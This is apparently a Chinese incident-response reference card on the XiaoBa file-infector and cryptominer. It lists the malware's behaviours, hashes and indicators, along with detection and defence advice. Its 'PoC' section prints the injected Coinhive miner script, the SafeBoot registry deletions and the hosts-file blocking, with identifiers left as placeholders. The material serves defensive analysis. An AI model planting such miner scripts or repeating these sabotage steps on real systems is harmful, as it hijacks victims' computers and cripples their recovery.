---
id: defense-incident-response-xiaoba-file-infector-miner-ttps
title: XiaoBa（PE_XIAOBAMINER）文件感染器+挖矿 TTP 速查：.exe/.com/.scr/.pif 就地感染致宿主不再执行、*.html/*.htm 注入 Coinhive 脚本文、hosts 把杀软/取证域名指到 127.0.0.1、删 SafeBoot 键禁安全模式、删 .gho/.iso、伪装杀软路径自启
type: scenario
domain: defense
path: defense/incident-response
technique: xiaoba-file-infector-coinhive-injection-safe-boot-hosts-miner-ttps
tags:
- defense
- incident-response
- windows
- malware
- mining
- file-infector
- coinhive
- xmrig
- hosts
- safeboot
- uac
- ttps
- ioc
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1464
  verified_at: '2026-12-21T08:55:38+08:00'
  notes: 已对照原文与图 01-11 核对：PE_XIAOBAMINER 文件感染 .exe/.com/.scr/.pif(宿主不再执行、4KB~100M+、无感染标记可叠加感染、单文件曾含 10 个宿主残留)、*.html/*.htm 注入 Coinhive 脚本文(图 01/02)、删 SafeBoot Minimal/Network 键(图 04)、hosts 把杀软/取证域名指到 127.0.0.1(图 05)、伪装杀软目录 deepscan 路径自启(图 04/06，卡内已匿名化为某杀软占位)、*.gho/*.iso 删除、BlackMoon 封装与关 UAC 通知、两变种 sha256 与对照表(图 11，card 内哈希与图一致)均与原文一致。杀软厂商名/域名、打包与扫描站品牌、Coinhive site key、钱包地址均未入卡(以占位符替代)；XiaoBa/PE_XIAOBAMINER 家族名保留。domain=defense 与 path=defense/incident-response 一致；属威胁行为 TTP 速查卡，与库内既有挖矿家族 TTP 卡同类，非纯新闻。无受影响版本表述。dedup 唯一 duplicate 为卡片自身，related 均为其它家族卡。未新增 PoC 指标。
url: /docs/defense/incident-response/defense-incident-response-xiaoba-file-infector-miner-ttps/
draft: false
kb_aliases:
- XiaoBa
- PE_XIAOBAMINER
- XiaoBa 文件感染器
- XiaoBa 挖矿
- XiaoBa 勒索软件变种
- 文件感染器 + 浏览器挖矿
- .exe 就地感染 挖矿
---

## 一句话结论

XiaoBa（PE_XIAOBAMINER）是沿用 XiaoBa 勒索软件代码改写的「文件感染器 + 挖矿 + 蠕虫」复合样本：感染 .exe/.com/.scr/.pif 并在宿主运行时抢先执行自身（宿主原功能不再执行）、向 *.html/*.htm 注入 Coinhive 挖矿脚本（部分变种还带 32/64 位 XMRig），同时删 SafeBoot 注册表键禁安全模式、改 hosts 把杀软/取证相关域名全部指到 127.0.0.1、删除 .gho/.iso 备份镜像、释放副本到伪装路径（某杀软目录下的主动防御程序名或 %SystemRoot%\svchost.exe）自启，两变种均经 BlackMoon 封装并关闭 UAC 通知。

## 原理

- **文件感染（file infector）**：遍历并感染 `.exe`、`.com`、`.scr`、`.pif` 四类文件，把恶意代码融合进宿主文件（图：PE_XIAOBAMINER → NORMAL.EXE → 被感染的 NORMAL.EXE）。被感染文件运行时先跑恶意代码，宿主原功能不再执行（原文："保持主机代码完整但不执行"）；感染不设文件大小限制（4KB～100M+），也不留感染标记，导致可被反复感染（Re-Infection / Re-Infection (2) 图），一个被感染文件里曾见 10 个宿主残留，既占内存也占磁盘。
- **网页挖矿注入**：向 `*.html`、`*.htm` 注入 Coinhive 脚本文（`<script src=".../coinhive.min.js">` + `CoinHive.Anonymous('<site key>').start()`），浏览器打开受感染页面即跑 CPU 挖矿（变种把注入脚本与 XMRig 配置/二进制放在一起，含 32/64 位 XMRig 与含矿池/钱包的 config.json）。
- **持久化/伪装**：开机自动启动时释放并执行恶意副本，路径伪装成安全软件的自启/主动防御组件：
  - `%SystemRoot%\<某杀软>\<某杀软>Safe\deepscan\<主动防御组件>.exe`（借杀软目录与文件名躲避查看）
  - 其他变种：`%SystemRoot%\svchost.exe`
- **防御规避**：
  - 删除 SafeBoot 注册表键：`HKLM\SYSTEM\ControlSet001\Control\SafeBoot\Minimal` 与 `...\Control\SafeBoot\Network` —— 让系统无法进入安全模式（安全模式下杀软常可手工清理）。
  - 改 hosts：把大量杀毒厂商官网、在线病毒扫描/取证站点（图 5：十余个安全厂商与扫描站域名）解析到 `127.0.0.1`，阻断受害者查资料/上报取证。
  - 用 BlackMoon 封装器加壳，并关闭 Windows UAC 通知（避免弹框暴露）。
- **破坏/清理备份**：删除 `*.gho`（磁盘镜像备份）与 `*.iso`（光盘镜像）文件，毁掉系统恢复镜像。
- **家族关系**：与 XiaoBa 勒索软件代码结构高度相似（Ransom_XIAOBA vs PE_XIAOBAMINER 代码对比图），推测是同一开发者或同源代码删除勒索功能后改造为挖矿感染器；两变种共享同一 Coinhive site key、同样感染四类扩展、同用 BlackMoon 封装。

## 触发条件

- 受害者执行被感染的 `.exe/.com/.scr/.pif`（宿主即变成恶意入口），或打开被注入 Coinhive 脚本的 `.html/.htm`（浏览器挖矿）。
- Variant 2 还可经可移动驱动器（U 盘等）传播（原文变种对照表）。
- 宿主为 Windows；可写入 `%SystemRoot%` 与 `%ProgramFiles%` 等目录，能改注册表与 hosts（通常需管理员权限）。
- 2.x 变种：攻击者须先把矿机/配置落地，XMRig 按 OS 版本（32/64 位）投放。

## 利用步骤

（按原文行为链还原，非攻击者视角的操纵步骤）

1. 执行被感染的可执行文件 → 释放并运行恶意副本（伪装路径 `%SystemRoot%\<某杀软>\<某杀软>Safe\deepscan\<主动防御组件>.exe` 或 `%SystemRoot%\svchost.exe`），随后走自动启动。
2. 删 SafeBoot 键（Minimal/Network）禁安全模式；改 hosts 屏蔽杀软/取证域名（全部指向 127.0.0.1）。
3. 遍历目录感染 `*.exe`、`*.com`、`*.scr`、`*.pif`（含 `%SystemRoot%`、`%ProgramFiles%`）；向 `*.html`、`*.htm` 注入 Coinhive 脚本（变种附带 XMRig 32/64 位 + config.json）。
4. 删除 `*.gho`、`*.iso` 备份镜像。
5. 挖矿：浏览器端 Coinhive 脚本 / 本地 XMRig（config.json 指定矿池与钱包）；关闭 UAC 通知、BlackMoon 加壳；Variant 2 经可移动驱动器继续传播。

## PoC

```text
# 原文行为观测（无攻击者 PoC，以下为样本行为/画面要点）
# 1) 注入脚本（*.html/*.htm），图 2
<script type="text/javascript" src="https://<coinhive-host>/lib/coinhive.min.js"></script>
<script>
  var miner = new CoinHive.Anonymous('<site-key>');
  miner.start();
</script>

# 2) 伪装自启路径（图 6）
%SystemRoot%\<某杀软>\<某杀软>Safe\deepscan\<主动防御组件>.exe   # 变种：%SystemRoot%\svchost.exe

# 3) 删除 SafeBoot 键（图 4）
HKLM\SYSTEM\ControlSet001\Control\SafeBoot\Minimal   (delete key)
HKLM\SYSTEM\ControlSet001\Control\SafeBoot\Network   (delete key)

# 4) hosts 重定向（图 5，节选格式）
127.0.0.1  <杀软厂商域名A>
127.0.0.1  <杀软厂商域名B>
127.0.0.1  <在线病毒扫描站域名>
...        （十余个安全/取证相关域名）

# 5) 文件处理函数（图 7 反编译）
FN_TRAVERSE_FILES_AND_DIR(*.scr -> FN_PREPEND_1)
FN_TRAVERSE_FILES_AND_DIR(*.pif -> FN_PREPEND_2)
FN_TRAVERSE_FILES_AND_DIR(*.html -> FN_SCRIP_INJECT)
FN_TRAVERSE_FILES_AND_DIR(*.htm  -> FN_SCRIP_INJECT_0)
FN_TRAVERSE_FILES_AND_DIR(*.gho  -> FN_FILE_DELETE)
```

```text
# 变种对照（图 11）
Variant 1 sha256: 6d870d18702c0871fb0d00db629dab94757090467c4d9b1420e1e9518779a285
  - 按 OS 投放 XMRig 32/64 位 + 非二进制 config.json（含矿池/用户名/钱包）
Variant 2 sha256: 11abb44de53807e32980a010a473514694f901841e63ab33f5e0ff8754009b47
  - 经可移动驱动器传播；改 hosts 屏蔽杀软/取证站点；删 *.gho / *.iso
# 共同点：Coinhive 感染 *.htm/*.html（同一 site key）；感染 .exe/.com/.scr/.pif；BlackMoon 封装；关 UAC 通知
```

## 变体与关联

- 同类挖矿木马 TTP：[[defense-incident-response-webcobra-miner-ttps]]、[[defense-incident-response-rdpminer-rdp-bruteforce-mining-worm-ttps]]、[[defense-incident-response-rocke-miner-git-hfs-cron-bashf-bashg-termhost-ttps]]。
- 浏览器端 Coinhive 挖矿关联：[[web-generic-ios-landing-page-coinhive-browser-mining]]（落地页注入 CoinHive.Anonymous 的网页挖矿变体）、[[web-generic-wasm-browser-cryptojacking-js-probe-fallback]]。
- 矿池配置提取（应急取证）：[[code-analysis-dynamic-debugging-miner-pool-address-extraction-static-xmrig-config-dynamic-getaddrinfow-breakpoint]]、[[defense-incident-response-windows-xmrig-rdp-bruteforce-triage]]。
- 变体：Variant 1（XMRig 组件按 OS 投放）与 Variant 2（可移动驱动器传播 + hosts/删镜像）；同一 site key 的两个变种同源或同源代码二次开发。
- 注意：本样本是"文件感染器"而非普通勒索加密——被感染宿主的功能会失效，且可叠加感染。

## 检测与防御

- 检测（主机）：`HKLM\SYSTEM\ControlSet001\Control\SafeBoot\Minimal|Network` 被删除；hosts 中大批安全/取证域名 → 127.0.0.1；`%SystemRoot%\<某杀软>\...\deepscan\*.exe` 与 `%SystemRoot%\svchost.exe` 存在异常自启项；`.exe/.com/.scr/.pif` 文件哈希变化且运行行为异常（宿主程序不执行原功能）；html/htm 中出现 `coinhive`/`CoinHive.Anonymous` 字样；`.gho/.iso` 缺失；CPU 异常占用与浏览器挖矿；可移动驱动器上的 `.exe/.com/.scr/.pif` 感染。
- 检测（网络）：访问 Coinhive 相关域名/矿池；XMRig 矿池连接。
- 防御：保持 AV/EDR 更新（样本为 2018 年；以家族特征查杀）；限制写 `%SystemRoot%`/hosts/注册表；只允许签名单执行白名单（AppLocker/WDAC）；备份镜像离线保存；U 盘禁用自动运行并对写保护盘扫描；应急时从干净介质恢复 SafeBoot 键、hosts 与 .gho/.iso 备份。
